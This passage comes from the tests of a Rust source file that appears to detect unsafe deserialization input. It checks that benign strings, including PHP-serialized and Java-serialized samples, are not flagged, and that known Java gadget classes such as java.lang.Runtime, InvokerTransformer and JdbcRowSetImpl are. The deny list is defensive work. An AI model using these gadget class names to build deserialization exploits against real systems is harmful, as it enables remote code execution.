            "the process.exit is near",
            "in process",
            "process: a",
            "require('events')",
            "require(['jquery'])",
            "require(\"path\")",
            "we require (fs)",
            "O:8:\"stdClass\":1:{s:1:\"a\";i:1;}",
            "a:2:{s:2:\"id\";i:5;s:4:\"name\";s:3:\"Ann\";}",
            "YToxOntzOjI6ImlkIjtpOjU7fQ==",
            "Tzo",
            "O: 5\" wide",
            "Name:3:\"a\"",
            "50%x(2)",
            "20%xl",
            "prO0ABle",
            "xrO0ABc",
            "a/AAEAAAD/////",
            "com.example.shop",
            "com.alibaba",
            "ch.example.app",
            // An object of the application itself: com.example.shop.Cart
            "rO0ABXNyABVjb20uZXhhbXBsZS5zaG9wLkNhcnQAAAAAAAAAAQIAAHhw",
            "getting class",
            "forName",
            "Execute the plan (today)?",
            "db.example.com",
            "print (out)",
            "the file.open button",
            "execute order 66",
            "faced00051",
            "/wicket/resource/org.apache.wicket.Page/styles/a-ver-1.css",
            "Use DownloadString for a text and DownloadFile for a file",
        ]
        .into_iter()
        .filter(|text| takes_hold(text.as_bytes()));
        assert_eq!(found.collect::<Vec<_>>(), [""; 0]);
    }

    #[test]
    fn knows_the_name_of_a_class_that_nobody_may_build() {
        for text in [
            "java.lang.Runtime",
            "java.lang.ClassLoader",
            "org.apache.commons.collections.functors.InvokerTransformer",
            "System.IO.File, mscorlib",
            "com.sun.rowset.JdbcRowSetImpl",
            "!!javax.script.ScriptEngineManager",
        ] {
            assert!(is_class(text.as_bytes()), "{text}");
        }
        for text in [
            "",
            "java.util.ArrayList",
            "java.lang.String",
            "com.example.Order",
            "org.example",
            "java.lang.RuntimeException",
            "java.io.FileNotFoundException: a.txt",
            "com.facebook.katana",
            "System",
            "ch.example",
            "org.apache.struts.taglib.html.TOKEN",
        ] {
            assert!(!is_class(text.as_bytes()), "{text}");
        }
    }
}
